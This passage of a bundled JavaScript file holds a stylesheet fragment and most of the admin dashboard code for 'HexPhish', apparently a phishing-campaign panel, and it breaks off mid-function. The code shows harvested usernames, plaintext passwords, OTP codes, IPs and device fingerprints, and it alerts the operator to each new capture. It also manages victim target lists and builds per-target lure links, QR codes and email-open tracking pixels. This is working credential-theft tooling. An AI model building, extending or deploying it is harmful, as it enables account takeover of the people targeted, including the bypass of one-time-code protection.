button.danger { color: #ff7b72; }
button:disabled { opacity: .45; cursor: not-allowed; }
.tabs { display: flex; gap: 6px; overflow-x: auto; padding: 4px 0 10px; scrollbar-width: none; position: sticky; top: 55px; z-index: 8; background: #0d1117; }
.tabs::-webkit-scrollbar { display: none; }
.tabs button { white-space: nowrap; flex: 0 0 auto; background: transparent; border-color: transparent; color: #8b949e; padding: 7px 11px; }
.tabs button.active { background: #161b22; border-color: #30363d; color: #e6edf3; }
.stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(64px, 1fr)); gap: 6px; margin: 6px 0 10px; }
.stat { background: #161b22; border: 1px solid #21262d; border-radius: 10px; padding: 9px 5px; text-align: center; }
.stat .n { font-size: 18px; font-weight: 700; line-height: 1.15; }
.stat .l { font-size: 10px; color: #8b949e; text-transform: uppercase; letter-spacing: .4px; margin-top: 3px; }
.stat.cred .n { color: #ff7b72; } .stat.otp .n { color: #ffa657; } .stat.click .n { color: #e3b341; }
.stat.open .n { color: #79c0ff; } .stat.visit .n { color: #c49bff; } .stat.fp .n { color: #56d4dd; }
.toolbar { display: flex; flex-wrap: wrap; gap: 8px; margin: 10px 0; }
.toolbar select, .toolbar input { flex: 1 1 130px; width: auto; }
.panel { background: #161b22; border: 1px solid #21262d; border-radius: 10px; padding: 12px; margin-bottom: 12px; }
.panel h3 { margin: 0 0 8px; font-size: 13px; color: #c9d1d9; font-weight: 600; }
.panel .row { display: flex; gap: 8px; flex-wrap: wrap; align-items: center; }
.panel .row input { flex: 1 1 120px; }
.panel .row select { flex: 1 1 140px; width: auto; }
.grid2 { display: grid; grid-template-columns: 1fr; gap: 4px 12px; }
@media (min-width: 680px) { .grid2 { grid-template-columns: 1fr 1fr; } }
.checks { display: flex; flex-wrap: wrap; gap: 6px 14px; margin-top: 6px; }
.checks label { display: inline-flex; align-items: center; gap: 6px; margin: 0; font-size: 12.5px; color: #c9d1d9; }
.checks input { width: auto; }
.hint { color: #8b949e; font-size: 12px; line-height: 1.5; margin: 6px 0; }
.hint code { background: #0d1117; border: 1px solid #21262d; border-radius: 4px; padding: 1px 4px; font-size: 11px; }
.link-out { display: flex; gap: 8px; margin-top: 8px; }
.link-out input { font-size: 12px; font-family: ui-monospace, Menlo, Consolas, monospace; flex: 1; }
.events { display: flex; flex-direction: column; gap: 10px; }
.event { background: #161b22; border: 1px solid #21262d; border-radius: 10px; padding: 11px 12px; }
.event.credential { border-left: 3px solid #f85149; } .event.otp { border-left: 3px solid #ffa657; }
.event.click { border-left: 3px solid #d29922; } .event.open { border-left: 3px solid #388bfd; }
.event.visit { border-left: 3px solid #8957e5; } .event.fp { border-left: 3px solid #39c5cf; }
.ev-head { display: flex; align-items: center; justify-content: space-between; gap: 8px; margin-bottom: 8px; }
.badge { font-size: 10.5px; font-weight: 700; text-transform: uppercase; letter-spacing: .5px; padding: 2px 8px; border-radius: 20px; }
.badge.credential { background: #4a1519; color: #ff8e8e; } .badge.otp { background: #4a2c12; color: #ffb77c; }
.badge.click { background: #3a2f12; color: #f0c96a; } .badge.open { background: #12303f; color: #7bd0f0; }
.badge.visit { background: #2a1a3f; color: #c49bff; } .badge.fp { background: #0f3538; color: #7ee3ea; }
.raw { margin-top: 7px; padding: 7px 9px; background: #0d1117; border: 1px solid #21262d; border-radius: 6px; color: #9aa5b1; font-size: 11px; white-space: pre-wrap; overflow-wrap: anywhere; font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; }
.time { color: #8b949e; font-size: 11px; }
.kw { display: grid; grid-template-columns: 86px 1fr; gap: 4px 10px; font-size: 13px; }
.kw .k { color: #8b949e; font-size: 11.5px; padding-top: 1px; }
.kw .v { overflow-wrap: anywhere; white-space: pre-wrap; }
.mono { font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; }
.pw { color: #ffb86b; font-weight: 600; font-size: 14px; }
.otp { color: #ffa657; font-weight: 700; font-size: 15px; letter-spacing: 2px; }
.ua { margin-top: 7px; padding-top: 7px; border-top: 1px dashed #30363d; color: #8b949e; font-size: 11px; overflow-wrap: anywhere; }
details.meta { margin-top: 6px; } details.meta summary { cursor: pointer; color: #58a6ff; font-size: 11.5px; }
details.meta pre { margin: 6px 0 0; padding: 8px; background: #0d1117; border: 1px solid #21262d; border-radius: 6px; font-size: 11px; white-space: pre-wrap; overflow-wrap: anywhere; color: #9aa5b1; }
.empty { text-align: center; color: #8b949e; padding: 34px 0; font-size: 13.5px; }
.campaign { border: 1px solid #21262d; border-radius: 8px; padding: 10px 11px; margin-bottom: 8px; background: #0d1117; }
.campaign .name { font-weight: 700; font-size: 14px; }
.campaign .meta { color: #8b949e; font-size: 11.5px; margin-top: 3px; line-height: 1.5; }
.campaign .row { margin-top: 8px; }
.campaign .row button, .campaign .row .btn { padding: 6px 10px; font-size: 12px; }
.pill { display: inline-block; font-size: 10px; border-radius: 10px; padding: 1px 7px; margin-right: 4px; background: #21262d; color: #8b949e; }
.pill.on { background: #12361f; color: #56d364; } .pill.off { background: #3a1518; color: #ff7b72; } .pill.otp { background: #4a2c12; color: #ffa657; }
.targets { margin-top: 10px; display: flex; flex-direction: column; gap: 6px; max-height: 380px; overflow: auto; }
.target { display: flex; align-items: center; justify-content: space-between; gap: 8px; background: #0d1117; border: 1px solid #21262d; border-radius: 8px; padding: 8px 10px; font-size: 12.5px; flex-wrap: wrap; }
.target .who { min-width: 0; flex: 1 1 160px; overflow-wrap: anywhere; }
.target .acts { display: flex; gap: 5px; flex-wrap: wrap; }
.target .acts button, .target .acts a { padding: 5px 8px; font-size: 11.5px; }
.funnel { display: flex; flex-direction: column; gap: 8px; }
.fstep { display: flex; align-items: center; gap: 8px; font-size: 12.5px; }
.fstep .flabel { width: 88px; color: #8b949e; flex: 0 0 auto; }
.fbarwrap { flex: 1; background: #0d1117; border: 1px solid #21262d; border-radius: 6px; height: 22px; overflow: hidden; }
.fbar { height: 100%; background: linear-gradient(90deg, #1f6feb, #58a6ff); min-width: 2px; transition: width .3s; }
.fstep .fnum { width: 96px; text-align: right; flex: 0 0 auto; font-family: ui-monospace, Menlo, monospace; font-size: 11.5px; }
.chart { display: flex; flex-direction: column; gap: 6px; }
.bar { display: flex; align-items: center; gap: 8px; font-size: 12px; }
.bar .bl { width: 112px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; color: #c9d1d9; flex: 0 0 auto; }
.bar .bt { flex: 1; height: 9px; background: #0d1117; border-radius: 5px; overflow: hidden; border: 1px solid #21262d; }
.bar .bf { height: 100%; background: #1f6feb; border-radius: 5px; }
.bar .bn { width: 42px; text-align: right; color: #8b949e; font-family: ui-monospace, Menlo, monospace; font-size: 11px; flex: 0 0 auto; }
.table-wrap { overflow-x: auto; }
table.rep { width: 100%; border-collapse: collapse; font-size: 12px; }
table.rep th, table.rep td { text-align: left; padding: 6px 8px; border-bottom: 1px solid #21262d; white-space: nowrap; }
table.rep th { color: #8b949e; font-weight: 600; font-size: 11px; text-transform: uppercase; letter-spacing: .4px; }
.qrbox { margin-top: 10px; display: flex; gap: 12px; align-items: center; flex-wrap: wrap; }
.qrbox img { background: #fff; padding: 8px; border-radius: 10px; width: 190px; height: 190px; }
.report-head { margin: 4px 0 10px; } .report-head h2 { margin: 0; font-size: 18px; }
.toast { position: fixed; left: 50%; bottom: 22px; transform: translateX(-50%); background: #1f6feb; color: #fff; font-size: 13px; padding: 9px 16px; border-radius: 20px; opacity: 0; pointer-events: none; transition: opacity .2s; z-index: 30; max-width: 90vw; text-align: center; }
.toast.show { opacity: 1; }
.foot { color: #6e7681; font-size: 11px; text-align: center; margin-top: 16px; }
[hidden] { display: none !important; }
@media print {
  body { background: #fff; color: #111; padding: 0; }
  .topbar, .tabs, .toast, .panel .row, button, .btn, .hint, #printReport { display: none !important; }
  .panel { border-color: #ccc; background: #fff; break-inside: avoid; }
  .report-head h2 { color: #111; } .sub, .bar .bl, .fstep .flabel, .fstep .fnum, .bar .bn { color: #333; }
  .bar .bt, .fbarwrap, .fbar { border-color: #999; }
  .fbar { background: #333 !important; -webkit-print-color-adjust: exact; print-color-adjust: exact; }
  .bar .bf { background: #555 !important; -webkit-print-color-adjust: exact; print-color-adjust: exact; }
  table.rep th, table.rep td { border-color: #ccc; color: #111; }
  main { max-width: none; padding: 0; }
}
`;
  }
});

// lib/app_js.js
var APP_JS;
var init_app_js = __esm({
  "lib/app_js.js"() {
    APP_JS = String.raw`(function () {
  "use strict";
  var params = new URLSearchParams(location.search);
  var token = params.get("token") || sessionStorage.getItem("hx_admin_token") || "";
  if (params.get("token")) {
    sessionStorage.setItem("hx_admin_token", params.get("token"));
    params.delete("token");
    var rest = params.toString();
    history.replaceState(null, "", location.pathname + (rest ? "?" + rest : "") + location.hash);
  }
  var sharedText = [params.get("title"), params.get("text"), params.get("url")].filter(Boolean).join(" ").trim();

  var $ = function (id) { return document.getElementById(id); };
  var gate = $("gate"), app = $("app"), gateMsg = $("gateMsg"), toastEl = $("toast");
  var state = { events: [], stats: {}, campaigns: [], settings: {}, analytics: null, targets: [], role: "admin", tab: "captures", lastMaxId: 0, firstLoad: true, timer: null, toastTimer: null, tgCampaign: "", deferredInstall: null };

  function toast(msg) {
    toastEl.textContent = msg;
    toastEl.classList.add("show");
    clearTimeout(state.toastTimer);
    state.toastTimer = setTimeout(function () { toastEl.classList.remove("show"); }, 2200);
  }
  function el(tag, cls, text) {
    var n = document.createElement(tag);
    if (cls) n.className = cls;
    if (text !== undefined && text !== null) n.textContent = String(text);
    return n;
  }
  function fmtTime(iso) {
    try { var d = new Date(iso); return isNaN(d.getTime()) ? iso : d.toLocaleString(); } catch (e) { return iso; }
  }
  function clip(s, n) { s = String(s || ""); return s.length > n ? s.slice(0, n - 1) + "…" : s; }
  function escHtml(v) { return String(v == null ? "" : v).replace(/[&<>"']/g, function (ch) { return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[ch]; }); }
  function copyText(text, okMsg) {
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(text).then(function () { toast(okMsg || "Copied"); }, function () { fallbackCopy(text, okMsg); });
    } else fallbackCopy(text, okMsg);
  }
  function fallbackCopy(text, okMsg) {
    var ta = document.createElement("textarea");
    ta.value = text; ta.style.position = "fixed"; ta.style.opacity = "0";
    document.body.appendChild(ta); ta.select();
    try { document.execCommand("copy"); toast(okMsg || "Copied"); } catch (e) { toast("Copy failed — long-press to copy"); }
    document.body.removeChild(ta);
  }
  function isAdmin() { return state.role === "admin"; }
  function applyRole() {
    var admin = isAdmin();
    var nodes = document.querySelectorAll("[data-admin-only]");
    for (var i = 0; i < nodes.length; i++) {
      var n = nodes[i];
      if (!admin) {
        if (n.tagName === "FORM" || n.tagName === "TEXTAREA" || n.tagName === "INPUT" || n.tagName === "SELECT") n.disabled = true;
        else n.hidden = true;
      } else {
        n.disabled = false;
        if (n.hasAttribute("data-admin-only") && n.tagName !== "FORM" && n.tagName !== "TEXTAREA" && n.tagName !== "INPUT" && n.tagName !== "SELECT") n.hidden = false;
      }
    }
    if (!admin) {
      $("clearBtn").hidden = true;
      var editables = document.querySelectorAll("#tab-settings input, #tab-settings textarea, #tab-settings button, #tab-templates input, #tab-templates textarea, #tab-templates button");
      for (var j = 0; j < editables.length; j++) editables[j].disabled = true;
    }
    $("updated").title = admin ? "Full admin access" : "Read-only viewer";
  }

  function showGate(msg) {
    gate.hidden = false; app.hidden = true;
    if (msg) gateMsg.textContent = msg;
    if (state.timer) { clearInterval(state.timer); state.timer = null; }
  }
  function showApp() { gate.hidden = true; app.hidden = false; }

  async function api(path, opts) {
    opts = opts || {};
    var headers = Object.assign({}, opts.headers || {}, { "Authorization": "Bearer " + token });
    if (opts.body && typeof opts.body === "object" && !(opts.body instanceof FormData)) {
      headers["Content-Type"] = "application/json";
      opts.body = JSON.stringify(opts.body);
    }
    var res = await fetch(path, Object.assign({}, opts, { headers: headers }));
    if (res.status === 401) { showGate("Invalid or expired token. Enter the correct admin or viewer token."); throw new Error("unauthorized"); }
    if (res.status === 403) { toast("Read-only viewer token cannot do that"); throw new Error("forbidden"); }
    if (!res.ok) {
      var msg = "HTTP " + res.status;
      try { var j = await res.json(); if (j && j.error) msg = j.error; } catch (e) {}
      throw new Error(msg);
    }
    return res;
  }

  // ---- sound / vibration / browser notification for new captures
  function beep() {
    try {
      var Ctx = window.AudioContext || window.webkitAudioContext;
      if (!Ctx) return;
      var ctx = new Ctx();
      var o = ctx.createOscillator(), g = ctx.createGain();
      o.type = "sine"; o.frequency.value = 880;
      g.gain.setValueAtTime(0.0001, ctx.currentTime);
      g.gain.exponentialRampToValueAtTime(0.12, ctx.currentTime + 0.02);
      g.gain.exponentialRampToValueAtTime(0.0001, ctx.currentTime + 0.35);
      o.connect(g); g.connect(ctx.destination); o.start(); o.stop(ctx.currentTime + 0.4);
      setTimeout(function () { try { ctx.close(); } catch (e) {} }, 800);
    } catch (e) {}
  }
  function notifyNew(list) {
    if (!list.length) return;
    if (navigator.vibrate) { try { navigator.vibrate([120, 60, 120]); } catch (e) {} }
    beep();
    var e = list[0];
    var title = "HexPhish: " + e.kind + " captured";
    var body = (e.campaign || "-") + " · " + (e.username || e.target || e.ip || "");
    toast(title + " — " + clip(body, 60));
    document.title = "(" + list.length + ") " + title + " — HexPhish";
    try {
      if (window.Notification && Notification.permission === "granted") new Notification(title, { body: body, icon: "/icon.svg" });
    } catch (err) {}
  }

  function addField(parent, key, value, cls) {
    if (value === undefined || value === null || value === "") return;
    parent.appendChild(el("div", "k", key));
    parent.appendChild(el("div", "v" + (cls ? " " + cls : ""), value));
  }

  function eventCard(ev) {
    var card = el("div", "event " + ev.kind);
    var head = el("div", "ev-head");
    var left = el("div");
    left.appendChild(el("span", "badge " + ev.kind, ev.kind));
    if (ev.variant) left.appendChild(el("span", "pill", "variant " + ev.variant));
    head.appendChild(left);
    head.appendChild(el("span", "time", "#" + ev.id + " · " + fmtTime(ev.created_at)));
    card.appendChild(head);

    var kw = el("div", "kw");
    addField(kw, "Campaign", ev.campaign, "mono");
    addField(kw, "Target", ev.target, "mono");
    if (ev.kind === "credential") {
      addField(kw, "Username", ev.username, "mono");
      addField(kw, "Password", ev.password, "mono pw");
    }
    if (ev.otp) addField(kw, "OTP", ev.otp, "mono otp");
    addField(kw, "IP", ev.ip, "mono");
    var place = [ev.city, ev.country].filter(Boolean).join(", ");
    if (place) addField(kw, "Location", place, "");
    if (ev.source) addField(kw, "Source", ev.source, "mono");
    if (ev.fp) addField(kw, "Device ID", ev.fp, "mono");
    card.appendChild(kw);

    if (ev.raw) card.appendChild(el("div", "raw", ev.raw));

    var meta = null;
    if (ev.meta) { try { meta = JSON.parse(ev.meta); } catch (e) { meta = null; } }
    if (meta) {
      var summary = [];
      if (meta.browser) summary.push(meta.browser + (meta.browser_version ? " " + meta.browser_version : ""));
      if (meta.os) summary.push(meta.os + (meta.os_version ? " " + meta.os_version : ""));
      if (meta.device) summary.push(meta.device);
      var line = summary.join(" · ");
      var det = document.createElement("details");
      det.className = "meta";
      var sum = document.createElement("summary");
      sum.textContent = line ? line + " · details" : "Device metadata";
      det.appendChild(sum);
      det.appendChild(el("pre", "", JSON.stringify(meta, null, 2)));
      card.appendChild(det);
    } else if (ev.user_agent) {
      card.appendChild(el("div", "ua", ev.user_agent));
    }
    if (ev.user_agent && meta) card.appendChild(el("div", "ua", ev.user_agent));
    return card;
  }

  function renderStats() {
    var defs = [["credential", "Creds", "cred"], ["otp", "OTP", "otp"], ["click", "Clicks", "click"], ["open", "Opens", "open"], ["visit", "Visits", "visit"], ["fp", "FP", "fp"], ["total", "Total", ""]];
    var row = $("statsRow");
    row.textContent = "";
    defs.forEach(function (d) {
      var box = el("div", "stat " + d[2]);
      box.appendChild(el("div", "n", Number(state.stats[d[0]] || 0)));
      box.appendChild(el("div", "l", d[1]));
      row.appendChild(box);
    });
  }

  function renderEvents() {
    var kind = $("fKind").value, src = $("fSource").value, camp = $("fCampaign").value, q = $("fSearch").value.trim().toLowerCase();
    var sel = $("fCampaign"), cur = sel.value;
    while (sel.options.length > 1) sel.remove(1);
    state.campaigns.forEach(function (c) {
      var campName = typeof c === "string" ? c : c.name;
      var opt = document.createElement("option");
      opt.value = campName; opt.textContent = campName;
      sel.appendChild(opt);
    });
    sel.value = (cur === "all" || state.campaigns.some(function (c) { return (typeof c === "string" ? c : c.name) === cur; })) ? cur : "all";
    camp = sel.value;

    var list = state.events.filter(function (ev) {
      if (kind !== "all" && ev.kind !== kind) return false;
      var evSrc = ev.source || "worker";
      if (src === "other") { if (evSrc === "worker" || evSrc === "pyphisher") return false; }
      else if (src !== "all" && evSrc !== src) return false;
      if (camp !== "all" && ev.campaign !== camp) return false;
      if (q) {
        var hay = [ev.username, ev.password, ev.otp, ev.target, ev.campaign, ev.ip, ev.country, ev.city, ev.user_agent, ev.source, ev.raw, ev.meta, ev.fp, ev.variant, ev.id].join(" ").toLowerCase();
        if (hay.indexOf(q) === -1) return false;
      }
      return true;
    });
    var wrap = $("events");
    wrap.textContent = "";
    if (!list.length) {
      wrap.appendChild(el("div", "empty", "No events match. Share a tracked link or open the preview page to test."));
      return;
    }
    list.forEach(function (ev) { wrap.appendChild(eventCard(ev)); });
  }

  // ---------------------------------------------------------------- campaigns & targets
  function publicBase() {
    var custom = String((state.settings && state.settings.public_url) || "").trim().replace(/\/+$/, "");
    return /^https?:\/\/[^\s/]+/i.test(custom) ? custom : location.origin;
  }
  function campaignLink(name, target) {
    return publicBase() + "/c/" + encodeURIComponent(name) + (target ? "/" + encodeURIComponent(target) : "");
  }
  function renderCampaignSelects() {
    var tg = $("tgCampaign"), list = $("lkCampaignList");
    if (!list) {
      list = document.createElement("datalist"); list.id = "lkCampaignList";
      document.body.appendChild(list);
    }
    var prev = tg.value || state.tgCampaign;
    tg.textContent = ""; list.textContent = "";
    state.campaigns.forEach(function (c) {
      var opt = document.createElement("option");
      opt.value = c.name; opt.textContent = c.name + (c.active ? "" : " (paused)");
      tg.appendChild(opt);
      var o2 = document.createElement("option"); o2.value = c.name; list.appendChild(o2);
    });
    if (prev && state.campaigns.some(function (c) { return c.name === prev; })) tg.value = prev;
    else if (state.campaigns.length) tg.value = state.campaigns[0].name;
    state.tgCampaign = tg.value;
  }
  function renderCampaigns() {
    var wrap = $("campaignList");
    wrap.textContent = "";
    if (!state.campaigns.length) {
      wrap.appendChild(el("div", "empty", "No campaigns yet — create one above to unlock expiry, click limits, OTP step, custom templates and per-campaign ingest tokens."));
      return;
    }
    state.campaigns.forEach(function (c) {
      var card = el("div", "campaign");
      var top = el("div");
      top.appendChild(el("span", "name", c.name));
      top.appendChild(el("span", "pill " + (c.active ? "on" : "off"), c.active ? "active" : "paused"));
      if (c.otp_mode) top.appendChild(el("span", "pill otp", "OTP"));
      if (c.one_time) top.appendChild(el("span", "pill", "one-time"));
      if (c.expires_at) top.appendChild(el("span", "pill", "expires " + fmtTime(c.expires_at)));
      if (c.max_clicks) top.appendChild(el("span", "pill", "max " + c.max_clicks + " clicks"));
      card.appendChild(top);
      var meta = [];
      if (c.description) meta.push(c.description);
      if (c.template) meta.push("template: " + c.template);
      if (c.redirect_url) meta.push("redirect: " + c.redirect_url);
      meta.push("ingest token: " + (c.ingest_token ? c.ingest_token.slice(0, 8) + "…" : "—"));
      card.appendChild(el("div", "meta", meta.join(" · ")));
      var row = el("div", "row");
      var copyBtn = el("button", "", "Copy link"); copyBtn.type = "button";
      copyBtn.addEventListener("click", function () { copyText(campaignLink(c.name), "Campaign link copied"); });
      row.appendChild(copyBtn);
      var qrBtn = el("button", "", "QR"); qrBtn.type = "button";
      qrBtn.addEventListener("click", function () { switchTab("links"); $("lkCampaign").value = c.name; $("lkFormat").value = "pretty"; updateLinks(); });
      row.appendChild(qrBtn);
      var tgBtn = el("button", "", "Targets"); tgBtn.type = "button";
      tgBtn.addEventListener("click", function () { $("tgCampaign").value = c.name; state.tgCampaign = c.name; loadTargets(); });
      row.appendChild(tgBtn);
      if (isAdmin()) {
        var editBtn = el("button", "", "Edit"); editBtn.type = "button";
        editBtn.addEventListener("click", function () { editCampaign(c); });
        row.appendChild(editBtn);
        var delBtn = el("button", "danger", "Delete"); delBtn.type = "button";
        delBtn.addEventListener("click", async function () {
          if (!confirm("Delete campaign '" + c.name + "' and its targets? Captured events stay.")) return;
          try { await api("/api/campaigns/" + encodeURIComponent(c.name), { method: "DELETE" }); toast("Campaign deleted"); refreshAll(); }
          catch (e) { toast("Delete failed: " + e.message); }
        });
        row.appendChild(delBtn);
      }
      card.appendChild(row);
      wrap.appendChild(card);
    });
  }
  function resetCampaignForm() {
    $("cfEditing").value = ""; $("cfName").value = ""; $("cfName").readOnly = false;
    $("cfDescription").value = ""; $("cfRedirect").value = ""; $("cfExpires").value = "";
    $("cfMaxClicks").value = "0"; $("cfTemplate").value = ""; $("cfIngest").value = "";
    $("cfOneTime").checked = false; $("cfOtp").checked = false; $("cfActive").checked = true;
  }
  function editCampaign(c) {
    $("cfEditing").value = c.name; $("cfName").value = c.name; $("cfName").readOnly = true;
    $("cfDescription").value = c.description || ""; $("cfRedirect").value = c.redirect_url || "";
    $("cfExpires").value = c.expires_at ? String(c.expires_at).slice(0, 16) : "";
    $("cfMaxClicks").value = c.max_clicks || 0; $("cfTemplate").value = c.template || "";
    $("cfIngest").value = c.ingest_token || "";
    $("cfOneTime").checked = !!c.one_time; $("cfOtp").checked = !!c.otp_mode; $("cfActive").checked = !!c.active;
    switchTab("campaigns");
    $("campaignForm").scrollIntoView({ behavior: "smooth", block: "start" });
  }
  async function saveCampaign(e) {
    if (e) e.preventDefault();
    if (!isAdmin()) return;
    var name = $("cfName").value.trim();
    if (!name) { toast("Campaign name required"); return; }
    var payload = {
      name: name,
      description: $("cfDescription").value.trim(),
      redirect_url: $("cfRedirect").value.trim(),
      expires_at: $("cfExpires").value ? new Date($("cfExpires").value).toISOString() : "",
      max_clicks: parseInt($("cfMaxClicks").value || "0", 10) || 0,
      one_time: $("cfOneTime").checked,
      otp_mode: $("cfOtp").checked,
      template: $("cfTemplate").value,
      active: $("cfActive").checked
    };
    try {
      var res = await api("/api/campaigns", { method: "POST", body: payload });
      var data = await res.json();
      toast("Campaign saved: " + data.campaign.name);
      $("cfIngest").value = data.campaign.ingest_token || "";
      $("cfEditing").value = data.campaign.name;
      $("cfName").readOnly = true;
      refreshAll();
    } catch (err) { toast("Save failed: " + err.message); }
  }

  function parseTargets(text) {
    var out = [];
    String(text || "").split(/\r?\n/).forEach(function (line) {
      var s = line.trim();
      if (!s) return;
      if (/^email(,|\s*$)/i.test(s) || /^e-?mail\s*,\s*name/i.test(s)) return; // header
      var email = s, name = "";
      var m = s.match(/^(.*?)<([^>]+)>/);
      if (m) { name = m[1].trim().replace(/^"|"$/g, ""); email = m[2].trim(); }
      else if (s.indexOf(",") !== -1) {
        var parts = s.split(",");
        email = parts[0].trim(); name = parts.slice(1).join(",").trim();
      } else if (/\s/.test(s) && s.indexOf("@") !== -1) {
        var sp = s.split(/\s+/);
        email = sp.pop(); name = sp.join(" ");
      }
      if (email) out.push({ email: email, name: name });
    });
    return out;
  }
  async function addTargets() {
    if (!isAdmin()) return;
    var camp = $("tgCampaign").value.trim();
    var targets = parseTargets($("tgBulk").value);
    if (!camp) { toast("Create/select a campaign first"); return; }
    if (!targets.length) { toast("Enter at least one target (one per line)"); return; }
    try {
      var res = await api("/api/targets", { method: "POST", body: { campaign: camp, targets: targets } });
      var data = await res.json();
      toast("Added " + data.added + " target(s)" + (data.skipped ? ", " + data.skipped + " already existed" : ""));
      $("tgBulk").value = "";
      if (data.campaign_created) await loadCampaigns();
      await loadTargets();
    } catch (err) { toast("Add failed: " + err.message); }
  }
  async function loadTargets() {
    state.tgCampaign = $("tgCampaign").value || "";
    var url = "/api/targets" + (state.tgCampaign ? "?campaign=" + encodeURIComponent(state.tgCampaign) : "");
    try {
      var res = await api(url);
      var data = await res.json();
      state.targets = data.targets || [];
      renderTargets();
    } catch (err) { if (String(err.message) !== "unauthorized") $("targetsList").textContent = "Could not load targets: " + err.message; }
  }
  function renderTargets() {
    var wrap = $("targetsList");
    wrap.textContent = "";
    if (!state.targets.length) {
      wrap.appendChild(el("div", "hint", "No targets for this campaign yet. Paste emails above or upload a CSV (one target per row; optional name column)."));
      return;
    }
    state.targets.forEach(function (t) {
      var row = el("div", "target");
      var who = el("div", "who");
      who.appendChild(el("div", "mono", t.email));
      var bits = [];
      if (t.name) bits.push(t.name);
      bits.push("opened " + (t.opened || 0) + " · clicked " + (t.clicked || 0) + " · submitted " + (t.submitted || 0) + " · OTP " + (t.otp || 0));
      who.appendChild(el("div", "meta", bits.join(" · ")));
      row.appendChild(who);
      var acts = el("div", "acts");
      var link = campaignLink(t.campaign || state.tgCampaign, t.token);
      var copy = el("button", "", "Copy link"); copy.type = "button";
      copy.addEventListener("click", function () { copyText(link, "Target link copied"); });
      acts.appendChild(copy);
      var open = el("a", "btn", "Open"); open.href = link; open.target = "_blank"; open.rel = "noopener";
      acts.appendChild(open);
      if (isAdmin()) {
        var del = el("button", "danger", "✕"); del.type = "button"; del.title = "Remove target";
        del.addEventListener("click", async function () {
          try { await api("/api/targets/" + t.id, { method: "DELETE" }); loadTargets(); } catch (e) { toast("Remove failed: " + e.message); }
        });
        acts.appendChild(del);
      }
      row.appendChild(acts);
      wrap.appendChild(row);
    });
  }

  // ---------------------------------------------------------------- analytics
  function bars(container, rows, labelKey, valueKey) {
    container.textContent = "";
    if (!rows || !rows.length) { container.appendChild(el("div", "hint", "No data yet.")); return; }
    var max = 0;
    rows.forEach(function (r) { var v = Number(r[valueKey] || 0); if (v > max) max = v; });
    rows.slice(0, 8).forEach(function (r) {
      var v = Number(r[valueKey] || 0);
      var b = el("div", "bar");
      var label = String(r[labelKey] === "" || r[labelKey] === null || r[labelKey] === undefined ? "(unknown)" : r[labelKey]);
      var bl = el("div", "bl", label); bl.title = label;
      b.appendChild(bl);
      var bt = el("div", "bt"); var bf = el("div", "bf"); bf.style.width = (max ? Math.max(2, Math.round(v / max * 100)) : 0) + "%"; bt.appendChild(bf); b.appendChild(bt);
      b.appendChild(el("div", "bn", String(v)));
      container.appendChild(b);
    });
  }
  function funnelStep(label, value, max, extra) {
    var step = el("div", "fstep");
    step.appendChild(el("div", "flabel", label));
    var wrap = el("div", "fbarwrap"); var bar = el("div", "fbar");
    bar.style.width = (max ? Math.max(1, Math.round(value / max * 100)) : 0) + "%";
    wrap.appendChild(bar); step.appendChild(wrap);
    step.appendChild(el("div", "fnum", value + (extra ? " · " + extra : "")));
    return step;
  }
  function renderAnalytics() {
    var a = state.analytics;
    if (!a) return;
    $("reportTitle").textContent = state.settings.report_title || "HexPhish Engagement Report";
    $("reportMeta").textContent = "Generated " + new Date().toLocaleString() + " · range " + (a.range || "all") + " · events " + (a.totals.total || 0) + " · credentials " + (a.totals.credential || 0);
    var f = a.funnel || {};
    var wrap = $("funnel"); wrap.textContent = "";
    var max = Math.max(1, f.opens || 0, f.clicks || 0, f.credentials || 0, f.otp || 0, f.targets || 0);
    var openToCred = f.opens ? (f.credentials / f.opens * 100).toFixed(1) + "%" : "—";
    var clickToCred = f.clicks ? (f.credentials / f.clicks * 100).toFixed(1) + "%" : "—";
    wrap.appendChild(funnelStep("Targets", f.targets || 0, max, ""));
    wrap.appendChild(funnelStep("Opens", f.opens || 0, max, f.targets ? (f.opens / f.targets * 100).toFixed(0) + "% of targets" : ""));
    wrap.appendChild(funnelStep("Clicks", f.clicks || 0, max, f.opens ? (f.clicks / f.opens * 100).toFixed(0) + "% of opens" : ""));
    wrap.appendChild(funnelStep("Credentials", f.credentials || 0, max, f.opens ? (f.credentials / f.opens * 100).toFixed(0) + "% of opens" : ""));
    wrap.appendChild(funnelStep("OTP codes", f.otp || 0, max, ""));
    wrap.appendChild(el("div", "hint", "Open → credential conversion: " + openToCred + " · Click → credential: " + clickToCred + (a.range ? " · " + a.range : "")));

    bars($("chartDay"), a.daily || [], "day", "n");
    bars($("chartCountry"), a.countries || [], "country", "n");
    bars($("chartBrowser"), a.browsers || [], "browser", "n");
    bars($("chartDevice"), a.devices || [], "device", "n");
    bars($("chartOs"), a.oses || [], "os", "n");
    bars($("chartVariant"), a.variants || [], "variant", "n");

    var perf = $("campaignPerf"); perf.textContent = "";
    var rows = a.campaigns || [];
    if (!rows.length) { perf.appendChild(el("div", "hint", "No campaign activity yet.")); return; }
    var table = el("table", "rep");
    var thead = el("thead"), tr = el("tr");
    ["Campaign", "Opens", "Clicks", "Creds", "OTP", "Visits", "Conv %"].forEach(function (h) { tr.appendChild(el("th", "", h)); });
    thead.appendChild(tr); table.appendChild(thead);
    var tb = el("tbody");
    rows.forEach(function (r) {
      var row = el("tr");
      var conv = r.opens ? (r.credential / r.opens * 100).toFixed(1) + "%" : "—";
      [r.campaign || "(none)", r.open || 0, r.click || 0, r.credential || 0, r.otp || 0, r.visit || 0, conv].forEach(function (v) { row.appendChild(el("td", "", v)); });
      tb.appendChild(row);
    });
    table.appendChild(tb); perf.appendChild(table);
  }

  // ---------------------------------------------------------------- links & QR
  function qrUrl(data) {
    return "https://api.qrserver.com/v1/create-qr-code/?size=220x220&margin=8&data=" + encodeURIComponent(data);
  }
  function buildWorkLink(c, u, tool, fmt) {
    var q = "c=" + encodeURIComponent(c) + "&u=" + encodeURIComponent(u);
    var origin = publicBase();
    if (fmt === "pretty" && c && tool !== "pixel") {
      var base = origin + "/c/" + encodeURIComponent(c) + (u ? "/" + encodeURIComponent(u) : "");
      if (tool === "login") base += "?direct=1";
      return base;
    }
    if (tool === "login") return origin + "/login?" + q;
    if (tool === "pixel") return origin + "/track/open.gif?" + q;
